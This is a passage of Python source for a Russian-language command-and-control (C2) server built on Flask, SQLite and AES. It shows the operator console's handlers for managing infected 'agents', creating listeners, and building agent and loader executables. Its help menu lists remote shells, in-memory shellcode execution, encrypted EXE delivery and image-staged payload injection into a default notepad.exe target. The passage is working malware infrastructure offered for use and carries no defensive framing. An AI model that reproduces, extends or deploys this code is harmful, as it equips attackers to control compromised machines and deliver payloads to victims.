            print(f'  {C.BOLD}{C.WHITE}Agent info{C.RESET}')
            print(f'  {C.CYAN}id       {C.RESET}: {agent["id"]}')
            print(f'  {C.CYAN}ip       {C.RESET}: {agent["ip"]}')
            print(f'  {C.CYAN}host     {C.RESET}: {info.get("host","?")}')
            print(f'  {C.CYAN}user     {C.RESET}: {info.get("user","?")}')
            print(f'  {C.CYAN}admin    {C.RESET}: {info.get("admin",0)}')
            print(f'  {C.CYAN}version  {C.RESET}: {info.get("version","?")}')
            print(f'  {C.CYAN}created  {C.RESET}: {time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(agent["created"]))}')
            print(f'  {C.CYAN}last_seen{C.RESET}: {time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(agent["last_seen"]))}')

        elif cmd.startswith('del '):
            aid_arg = cmd.split(' ', 1)[1]
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            if db_agent_delete(aid):
                c_ok(f'Удалён: {aid}')
            else:
                c_err(f'не найден: {aid}')

        elif cmd == 'cleanup':
            removed = db_agents_cleanup(86400)
            c_task(f'Удалено мёртвых агентов: {removed}')

        elif cmd.startswith('cleanup '):
            try:
                sec = int(cmd.split(' ', 1)[1])
            except ValueError:
                c_warn('usage: cleanup [seconds]')
                continue
            removed = db_agents_cleanup(sec)
            c_task(f'Удалено мёртвых агентов: {removed}')

        elif cmd == 'clear':
            removed = db_agents_clear_all()
            c_task(f'Удалено ВСЕХ агентов: {removed} (задачи, результаты, IP тоже)')

        elif cmd == 'listeners':
            listeners = db_listeners_list()
            if not listeners:
                c_warn('нет активных листенеров в БД')
                continue
            print(f'  {C.BOLD}{C.WHITE}{"ID":<4} {"NAME":<15} {"HOST":<16} {"PORT":<6} {"STATUS":<10} {"CREATED"}{C.RESET}')
            print(f'  {C.GREY}{"-"*75}{C.RESET}')
            for l in listeners:
                created = time.strftime('%H:%M:%S', time.localtime(l["created"]))
                status_color = C.GREEN if l["status"] == 'active' else C.RED
                print(f'  {C.CYAN}{l["id"]:<4}{C.RESET} {C.WHITE}{l["name"]:<15}{C.RESET} {l["host"]:<16} {l["port"]:<6} {status_color}{l["status"]:<10}{C.RESET} {created}')

        elif cmd.startswith('listener create '):
            parts = cmd.split(' ')
            if len(parts) < 5:
                c_warn('usage: listener create <name> <host> <port>')
                continue
            name, host, port_str = parts[2], parts[3], parts[4]

            try:
                port = int(port_str)
            except ValueError:
                c_err('Порт должен быть числом')
                continue

            listeners = db_listeners_list()
            if any(l["port"] == port for l in listeners):
                c_warn(f'Порт {port} уже занят другим листенером')
                continue

            db_listener_add(name, host, port)
            listeners = db_listeners_list()
            new_id = listeners[-1]['id']

            threading.Thread(
                target=run_listener,
                args=(host, port, name, new_id),
                daemon=True
            ).start()
            c_ok(f'Листенер "{name}" создан и сохранен в БД')

        elif cmd.startswith('build agent '):
            parts = cmd.split(' ')
            if len(parts) < 5:
                c_warn('usage: build agent <LHOST> <LPORT> <NAME>')
                continue
            lhost, lport, name = parts[2], parts[3], parts[4]
            c_info(f'Сборка агента: C2={lhost}:{lport}, Name={name}')

            agent_dir = os.path.expanduser("~/c2/agent")
            script_path = os.path.join(agent_dir, "build_agent.sh")

            try:
                res = subprocess.run([script_path, lhost, lport, name],
                                     cwd=agent_dir, capture_output=True, text=True)
                if res.returncode == 0:
                    c_ok(f'Агент {name}.exe успешно собран!')
                    print('\n'.join(res.stdout.strip().split('\n')[-3:]))
                    g_builds.append({"type": "agent", "name": name, "status": "success"})
                else:
                    c_err(f'Ошибка сборки агента:\n{res.stderr}')
            except Exception as e:
                c_err(f'Не удалось запустить скрипт сборки: {e}')

        elif cmd.startswith('build loader '):
            parts = cmd.split(' ')
            if len(parts) < 5:
                c_warn('usage: build loader <local|remote> <LHOST> <LPORT> [TARGET]')
                continue
            mode, lhost, lport = parts[2], parts[3], parts[4]
            target = parts[5] if len(parts) > 5 else "C:\\\\Windows\\\\System32\\\\notepad.exe"

            c_info(f'Сборка лоадера: Mode={mode}, C2={lhost}:{lport}')

            loader_dir = os.path.expanduser("~/c2/loader")
            script_path = os.path.join(loader_dir, "build_loader.sh")

            try:
                res = subprocess.run([script_path, "exe", mode, lhost, lport, target],
                                     cwd=loader_dir, capture_output=True, text=True)
                if res.returncode == 0:
                    c_ok(f'Лоадер (EXE) успешно собран!')
                    print('\n'.join(res.stdout.strip().split('\n')[-3:]))
                    g_builds.append({"type": "loader_exe", "mode": mode, "status": "success"})
                else:
                    c_err(f'Ошибка сборки лоадера:\n{res.stderr}')
            except Exception as e:
                c_err(f'Не удалось запустить скрипт сборки: {e}')

        elif cmd == 'builds':
            if not g_builds:
                c_warn('нет завершенных сборок в этой сессии')
                continue
            for b in g_builds:
                print(f'  {C.GREEN}[OK]{C.RESET} {b}')

        elif cmd == 'help':
            print(f'''
  {C.BOLD}{C.WHITE}Основные команды:{C.RESET}
  {C.CYAN}list{C.RESET}                       — список агентов (ID, IP, HOST, USER, ADMIN, VER, AGE)
  {C.CYAN}info <id>{C.RESET}                  — полная инфа по агенту
  {C.CYAN}shell{C.RESET}                      — запустить шелл у всех агентов
  {C.CYAN}shell start <id>{C.RESET}           — запустить шелл (start)
  {C.CYAN}shell exec <id> <cmd>{C.RESET}      — выполнить команду в шелле
  {C.CYAN}shell read <id>{C.RESET}            — прочитать вывод шелла
  {C.CYAN}shell stop <id>{C.RESET}            — остановить шелл
  {C.CYAN}task <id> <cmd>{C.RESET}            — алиас shell exec
  {C.CYAN}shellcode <id> <file.bin>{C.RESET}  — выполнить шеллкод в памяти (AES)
  {C.CYAN}exec <id> <file.exe>{C.RESET}       — зашифровать EXE (AES-CBC) и отправить агенту
  {C.CYAN}stage_url <id> <url>{C.RESET}       — отправить URL картинки (клиент скачает и инжектит)
  {C.CYAN}stage_local <id> <file.jpg>{C.RESET} — скопировать картинку в test.jpg и отправить URL
  {C.CYAN}exit <id>{C.RESET}                  — остановить агента
  {C.CYAN}results <id>{C.RESET}               — показать результаты
  {C.CYAN}del <id>{C.RESET}                   — удалить агента
  {C.CYAN}cleanup [seconds]{C.RESET}          — очистить мёртвых (>24ч)
  {C.CYAN}clear{C.RESET}                      — удалить ВСЕХ агентов

  {C.BOLD}{C.WHITE}Листенеры и билды:{C.RESET}
  {C.CYAN}listeners{C.RESET}                  — список листенеров (из БД)
  {C.CYAN}listener create <name> <h> <p>{C.RESET} — создать и запустить HTTP/HTTPS-листенер
  {C.CYAN}build agent <h> <p> <name>{C.RESET} — собрать агента
  {C.CYAN}build loader <l|r> <h> <p> [t]{C.RESET} — собрать лоадер
  {C.CYAN}builds{C.RESET}                     — история сборок в сессии

  {C.CYAN}exit{C.RESET}                       — выйти из консоли
''')
        else:
            c_err(f'неизвестная команда: {cmd} (help — справка)')


def auto_cleanup_thread():
    while True:
        time.sleep(3600)
        try:
            removed = db_agents_cleanup(86400)
            if removed > 0:
                c_task(f'Auto-cleanup: удалено {removed} мёртвых')
        except Exception as e:
            c_err(f'Auto-cleanup error: {e}')


def banner():
    print(f'''
{C.CYAN}{C.BOLD}  ╔══════════════════════════════════════════╗
  ║           C2 SERVER  v1.0                ║
  ║     Flask + SQLite + AES-256-CBC         ║
  ╚══════════════════════════════════════════╝{C.RESET}
''')


def ignore_sigint(sig, frame):
    pass


if __name__ == '__main__':
    signal.signal(signal.SIGINT, ignore_sigint)

    banner()
    db_init()
    c_ok(f'БД инициализирована: {DB_PATH}')
    c_info(f'STAGER_SECRET:    {STAGER_SECRET!r} ({"enabled" if STAGER_SECRET else "disabled"})')
    c_info(f'STAGER_TS_WINDOW: {STAGER_TS_WINDOW}s ({ "disabled" if STAGER_TS_WINDOW == 0 else "enabled" })')
    c_info(f'STAGER_FILE:      {STAGER_FILE}')
    c_info(f'DLL_FILE:         {DLL_FILE}')
    c_info(f'EXE_FILE:         {EXE_FILE}')
    c_info(f'IMAGE_FILE:       {IMAGE_FILE}')
    c_info(f'C2_HOST:          {C2_HOST}')
    c_info(f'C2_PORT:          {C2_PORT}')

    restore_listeners()

    t = threading.Thread(target=operator_console, daemon=True)
    t.start()

    t2 = threading.Thread(target=auto_cleanup_thread, daemon=True)
    t2.start()

    logging.getLogger('werkzeug').setLevel(logging.ERROR)

    c_ok(f'C2 сервер запущен на 0.0.0.0:{9443 if USE_HTTPS else 8081} ({ "HTTPS" if USE_HTTPS else "HTTP" })')
    print(f'{C.GREY}  (Ctrl+C игнорируется, выход — команда {C.CYAN}exit{C.GREY}){C.RESET}')
    print()
    try:
        if USE_HTTPS:
            app.run(host='0.0.0.0', port=9443, debug=False, threaded=True,
                    ssl_context=(CERT_FILE, KEY_FILE))
        else:
            app.run(host='0.0.0.0', port=8081, debug=False, threaded=True)
    except KeyboardInterrupt:
        print(f'\n{C.YELLOW}[*] Ctrl+C — игнорируем, используйте exit{C.RESET}')
        os._exit(0)